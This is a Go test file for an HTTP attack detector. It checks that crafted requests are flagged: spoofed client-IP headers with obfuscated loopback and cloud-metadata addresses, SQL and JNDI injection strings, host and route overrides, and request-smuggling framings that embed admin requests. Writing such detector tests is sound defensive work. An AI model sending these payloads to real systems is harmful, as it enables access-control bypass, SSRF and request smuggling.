//go:build minirehs_regions && secvec_accuracy_wip

package secvec_tests

import (
	"bytes"
	"crypto/sha256"
	"testing"

	sv "github.com/yaklang/secvec"
	"github.com/yaklang/secvec/telemetry"
)

func TestTrustHeaderPoisoningAndAllBaseIPCanonicalization(t *testing.T) {
	detector, err := sv.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	filter, err := sv.DefaultHTTPFilter()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := sv.DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w sv.HTTPRegionWorkspace

	scope, err := telemetry.NewScope([32]byte{1}, "svc", "route")
	if err != nil {
		t.Fatal(err)
	}
	win, err := telemetry.New(telemetry.Config{
		Engine:   sha256.Sum256([]byte("engine")),
		Model:    sha256.Sum256([]byte("model")),
		Settings: sha256.Sum256([]byte("settings")),
		Scope:    scope,
		Worker:   1,
		Interval: 1,
	})
	if err != nil {
		t.Fatal(err)
	}

	attacks := []struct {
		name     string
		raw      string
		wantFlag sv.HTTPTrustHeaderFlags
	}{
		{
			name:     "octal_loopback_xff",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-Forwarded-For: 0177.0.0.1\r\n\r\n",
			wantFlag: sv.HTTPTrustObfuscatedIP,
		},
		{
			name:     "octal_aws_imds_real_ip",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-Real-IP: 0251.0376.0251.0376\r\n\r\n",
			wantFlag: sv.HTTPTrustObfuscatedIP | sv.HTTPTrustMetadataTarget,
		},
		{
			name:     "hex_loopback_cf_connecting_ip",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nCF-Connecting-IP: 0x7f000001\r\n\r\n",
			wantFlag: sv.HTTPTrustObfuscatedIP,
		},
		{
			name:     "dotted_hex_true_client_ip",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nTrue-Client-IP: 0x7f.0.0.1\r\n\r\n",
			wantFlag: sv.HTTPTrustObfuscatedIP,
		},
		{
			name:     "decimal_int_loopback_fastly",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nFastly-Client-IP: 2130706433\r\n\r\n",
			wantFlag: sv.HTTPTrustObfuscatedIP,
		},
		{
			name:     "decimal_int_imds_x_client_ip",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-Client-IP: 2852039166\r\n\r\n",
			wantFlag: sv.HTTPTrustObfuscatedIP | sv.HTTPTrustMetadataTarget,
		},
		{
			name:     "short_bsd_2part_cluster_ip",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-Cluster-Client-IP: 127.1\r\n\r\n",
			wantFlag: sv.HTTPTrustObfuscatedIP,
		},
		{
			name:     "short_bsd_3part_azure_ip",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-Azure-ClientIP: 127.0.1\r\n\r\n",
			wantFlag: sv.HTTPTrustObfuscatedIP,
		},
		{
			name:     "hex_4in6_envoy_ip",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-Envoy-External-Address: [::ffff:7f00:1]\r\n\r\n",
			wantFlag: sv.HTTPTrustObfuscatedIP,
		},
		{
			name:     "deprecated_v4compat_v6_appengine",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-AppEngine-User-IP: ::127.0.0.1\r\n\r\n",
			wantFlag: sv.HTTPTrustObfuscatedIP,
		},
		{
			name:     "percent_encoded_xff",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-Forwarded-For: %31%32%37.0.0.1\r\n\r\n",
			wantFlag: sv.HTTPTrustObfuscatedIP,
		},
		{
			name:     "fullwidth_homoglyph_real_ip",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-Real-IP: １２７。０。０。１\r\n\r\n",
			wantFlag: sv.HTTPTrustObfuscatedIP,
		},
		{
			name:     "cloud_metadata_rfc7239_forwarded",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nForwarded: for=169.254.169.254;proto=http\r\n\r\n",
			wantFlag: sv.HTTPTrustMetadataTarget,
		},
		{
			name:     "alibaba_metadata_xff",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-Forwarded-For: 100.100.100.200\r\n\r\n",
			wantFlag: sv.HTTPTrustMetadataTarget,
		},
		{
			name:     "ipv6_imds_real_ip",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-Real-IP: [fd00:ec2::254]\r\n\r\n",
			wantFlag: sv.HTTPTrustMetadataTarget,
		},
		{
			name:     "sqli_inside_xff",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-Forwarded-For: 203.0.113.5' OR '1'='1\r\n\r\n",
			wantFlag: sv.HTTPTrustSyntaxInjection,
		},
		{
			name:     "jndi_inside_cf_ip",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nCF-Connecting-IP: ${jndi:ldap://198.51.100.9/a}\r\n\r\n",
			wantFlag: sv.HTTPTrustSyntaxInjection,
		},
		{
			name:     "impossible_loopback_before_public_hop",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-Forwarded-For: 127.0.0.1, 203.0.113.55\r\n\r\n",
			wantFlag: sv.HTTPTrustLoopbackSpoof | sv.HTTPTrustMultiHeaderConflict,
		},
		{
			name:     "duplicate_contradictory_xff",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-Forwarded-For: 127.0.0.1\r\nX-Forwarded-For: 198.51.100.9\r\n\r\n",
			wantFlag: sv.HTTPTrustMultiHeaderConflict,
		},
		{
			name:     "contradictory_single_ip_headers",
			raw:      "GET /api/v1/account HTTP/1.1\r\nHost: app.example.com\r\nX-Real-IP: 198.51.100.9\r\nCF-Connecting-IP: 203.0.113.42\r\n\r\n",
			wantFlag: sv.HTTPTrustMultiHeaderConflict,
		},
		{
			name:     "bypass_header_custom_ip_auth",
			raw:      "GET /admin HTTP/1.1\r\nHost: app.example.com\r\nX-Custom-IP-Authorization: 127.0.0.1\r\n\r\n",
			wantFlag: sv.HTTPTrustLoopbackSpoof,
		},
		{
			name:     "route_override_x_original_url",
			raw:      "GET /login HTTP/1.1\r\nHost: app.example.com\r\nX-Original-URL: /admin/users\r\n\r\n",
			wantFlag: sv.HTTPTrustRouteOverride,
		},
		{
			name:     "absolute_uri_host_mismatch",
			raw:      "GET http://trusted.example.com/reset HTTP/1.1\r\nHost: attacker.example.com\r\n\r\n",
			wantFlag: sv.HTTPTrustHostAuthorityConflict,
		},
		{
			name:     "forwarded_host_path_injection",
			raw:      "GET /reset HTTP/1.1\r\nHost: trusted.example.com\r\nX-Forwarded-Host: evil.example.com/hijack?\r\n\r\n",
			wantFlag: sv.HTTPTrustHostAuthorityConflict | sv.HTTPTrustSyntaxInjection,
		},
	}

	for _, tc := range attacks {
		t.Run(tc.name, func(t *testing.T) {
			raw := []byte(tc.raw)
			res, err := detector.DetectResultInto(raw, cfg, nil, &w, sv.HTTPInputComplete)
			if err != nil {
				t.Fatalf("DetectResultInto error: %v", err)
			}
			if !res.Alert || res.Review {
				t.Fatalf("expected clean Alert=true Review=false, got alert=%v review=%v", res.Alert, res.Review)
			}
			if res.Evidence.Field == nil || res.Evidence.Field.Location != sv.LocHeader {
				t.Fatalf("expected LocHeader evidence attribution, got %+v", res.Evidence)
			}
			if res.Evidence.Start <= 0 || res.Evidence.End <= res.Evidence.Start || res.Evidence.End > len(raw) {
				t.Fatalf("expected valid wire evidence span, got [%d, %d)", res.Evidence.Start, res.Evidence.End)
			}

			d, s, err := detector.ShadowInto(raw, cfg, nil, &w, sv.HTTPShadowOptions{Input: sv.HTTPInputComplete, Scores: true})
			if err != nil {
				t.Fatalf("ShadowInto error: %v", err)
			}
			if d.Regions.Stats.TrustHeaders&tc.wantFlag != tc.wantFlag {
				t.Fatalf("TrustHeaders = %#x, missing %#x", d.Regions.Stats.TrustHeaders, tc.wantFlag)
			}
			if !win.Record(len(raw), telemetry.NoBody, 1000, d, &s, nil) {
				t.Fatalf("telemetry.Window.Record rejected decision %+v", s)
			}

			// Legacy FilterInto must never leak screen-only behavior evidence
			legacy, err := filter.FilterInto(raw, cfg, nil, &w)
			if err != nil || legacy.Evidence.Kind != 0 {
				t.Fatalf("FilterInto leaked screen behavior: err=%v evidence=%+v", err, legacy.Evidence)
			}
		})
	}

	// Legitimate CDN, multi-hop reverse proxy, Kubernetes pod mesh, and IIS ARR pass-through traffic
	benign := []struct {
		name string
		raw  string
	}{
		{
			name: "standard_cdn_to_internal_lb_chain",
			raw:  "GET /api/v1/items?page=1 HTTP/1.1\r\nHost: shop.example.com\r\nX-Forwarded-For: 203.0.113.195, 70.41.3.18, 10.0.1.4\r\nX-Real-IP: 203.0.113.195\r\n\r\n",
		},
		{
			name: "internal_k8s_mesh_hops",
			raw:  "GET /healthz HTTP/1.1\r\nHost: order-svc.prod.svc\r\nX-Forwarded-For: 10.244.1.9, 10.244.0.1\r\nX-Real-IP: 10.244.1.9\r\n\r\n",
		},
		{
			name: "rfc7239_quoted_ipv6_and_obfuscated_node",
			raw:  "GET /catalog HTTP/1.1\r\nHost: shop.example.com\r\nForwarded: for=\"198.51.100.17:44321\";by=203.0.113.60;proto=https;host=\"shop.example.com\", for=\"[2001:db8:cafe::17]:4711\";by=_edge_node1\r\n\r\n",
		},
		{
			name: "xff_unknown_placeholder",
			raw:  "GET /catalog HTTP/1.1\r\nHost: shop.example.com\r\nX-Forwarded-For: unknown, 203.0.113.10\r\n\r\n",
		},
		{
			name: "matching_x_original_url_rewrite",
			raw:  "GET /orders/list HTTP/1.1\r\nHost: shop.example.com\r\nX-Original-URL: /orders/list\r\n\r\n",
		},
		{
			name: "matching_absolute_uri_default_port",
			raw:  "GET http://shop.example.com:80/orders/list HTTP/1.1\r\nHost: shop.example.com\r\n\r\n",
		},
	}

	for _, tc := range benign {
		t.Run("benign_"+tc.name, func(t *testing.T) {
			d, err := detector.DetectInto([]byte(tc.raw), cfg, nil, &w)
			if err != nil {
				t.Fatalf("DetectInto error: %v", err)
			}
			if d.Alert || d.Review || d.Incomplete {
				t.Fatalf("benign proxy request triggered false intervention: alert=%v review=%v incomplete=%v trust=%#x",
					d.Alert, d.Review, d.Incomplete, d.Regions.Stats.TrustHeaders)
			}
		})
	}
}

func TestDualViewHTTPSmugglingAndDesync(t *testing.T) {
	detector, err := sv.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := sv.DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w sv.HTTPRegionWorkspace

	cases := []struct {
		name          string
		raw           string
		wantSmuggling sv.HTTPSmugglingFlags
		wantSubstr    string
	}{
		{
			name: "cl_te_with_embedded_admin_request",
			raw: "POST / HTTP/1.1\r\n" +
				"Host: app.example.com\r\n" +
				"Content-Length: 44\r\n" +
				"Transfer-Encoding: chunked\r\n\r\n" +
				"0\r\n\r\n" +
				"GET /admin/delete?id=1 HTTP/1.1\r\n" +
				"Host: localhost\r\n\r\n",
			wantSmuggling: sv.HTTPSmuggleCLTEDesync | sv.HTTPSmuggleEmbeddedRequest,
			wantSubstr:    "GET /admin/delete?id=1 HTTP/1.1",
		},
		{
			name: "cl_cl_divergent_lengths",
			raw: "POST /login HTTP/1.1\r\n" +
				"Host: app.example.com\r\n" +
				"Content-Length: 4\r\n" +
				"Content-Length: 42\r\n\r\n" +
				"a=1&",
			wantSmuggling: sv.HTTPSmuggleCLConflict,
		},
		{
			name: "cl_signed_plus_desync",
			raw: "POST /login HTTP/1.1\r\n" +
				"Host: app.example.com\r\n" +
				"Content-Length: +4\r\n\r\n" +
				"a=1&",
			wantSmuggling: sv.HTTPSmuggleCLConflict,
		},
		{
			name: "te_ows_before_colon",
			raw: "POST /api HTTP/1.1\r\n" +
				"Host: app.example.com\r\n" +
				"Transfer-Encoding : chunked\r\n\r\n" +
				"0\r\n\r\n",
			wantSmuggling: sv.HTTPSmuggleTEObfuscated,
		},
		{
			name: "te_stacked_gzip_chunked",
			raw: "POST /api HTTP/1.1\r\n" +
				"Host: app.example.com\r\n" +
				"Transfer-Encoding: gzip, chunked\r\n\r\n" +
				"0\r\n\r\n",
			wantSmuggling: sv.HTTPSmuggleTEObfuscated,
		},
		{
			name: "te_obfuscated_xchunked",
			raw: "POST /api HTTP/1.1\r\n" +
				"Host: app.example.com\r\n" +
				"Transfer-Encoding: xchunked\r\n\r\n" +
				"0\r\n\r\n",
			wantSmuggling: sv.HTTPSmuggleTEObfuscated,
		},
		{
			name: "post_cl_surplus_embedded_request",
			raw: "POST /ping HTTP/1.1\r\n" +
				"Host: app.example.com\r\n" +
				"Content-Length: 3\r\n\r\n" +
				"a=1POST /internal/cron HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
			wantSmuggling: sv.HTTPSmuggleEmbeddedRequest,
			wantSubstr:    "POST /internal/cron HTTP/1.1",
		},
		{
			name: "forbidden_chunk_trailer_route_override",
			raw: "POST /upload HTTP/1.1\r\n" +
				"Host: app.example.com\r\n" +
				"Transfer-Encoding: chunked\r\n\r\n" +
				"3\r\nk=v\r\n0\r\n" +
				"X-Original-URL: /admin\r\n\r\n",
			wantSmuggling: sv.HTTPSmuggleTrailerFraming,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			raw := []byte(tc.raw)
			d, err := detector.DetectInto(raw, cfg, nil, &w)
			if err != nil {
				t.Fatalf("DetectInto error: %v", err)
			}
			if !d.Alert || d.Review {
				t.Fatalf("expected smuggling Alert=true Review=false, got alert=%v review=%v stats=%+v",
					d.Alert, d.Review, d.Regions.Stats)
			}
			if d.Evidence.Kind != sv.HTTPBehaviorSmuggling {
				t.Fatalf("expected HTTPBehaviorSmuggling, got %v", d.Evidence.Kind)
			}
			if d.Regions.Stats.Smuggling&tc.wantSmuggling != tc.wantSmuggling {
				t.Fatalf("Smuggling = %#x, missing %#x", d.Regions.Stats.Smuggling, tc.wantSmuggling)
			}
			if !d.Regions.Stats.ProtocolAnomaly() {
				t.Fatalf("expected ProtocolAnomaly() == true on smuggling frame")
			}

			res, err := detector.DetectResultInto(raw, cfg, nil, &w, sv.HTTPInputComplete)
			if err != nil {
				t.Fatalf("DetectResultInto error: %v", err)
			}
			if res.Family != sv.ClassCRLF || !res.ProtocolAnomaly {
				t.Fatalf("unexpected family=%q protocol_anomaly=%v", res.Family, res.ProtocolAnomaly)
			}
			if tc.wantSubstr != "" {
				if res.Evidence.Start <= 0 || res.Evidence.End > len(raw) ||
					!bytes.Contains(raw[res.Evidence.Start:res.Evidence.End], []byte(tc.wantSubstr)) {
					t.Fatalf("expected wire span [%d,%d) to contain %q, got %q",
						res.Evidence.Start, res.Evidence.End, tc.wantSubstr, raw[max(0, res.Evidence.Start):min(len(raw), res.Evidence.End)])
				}
			}
		})
	}
}
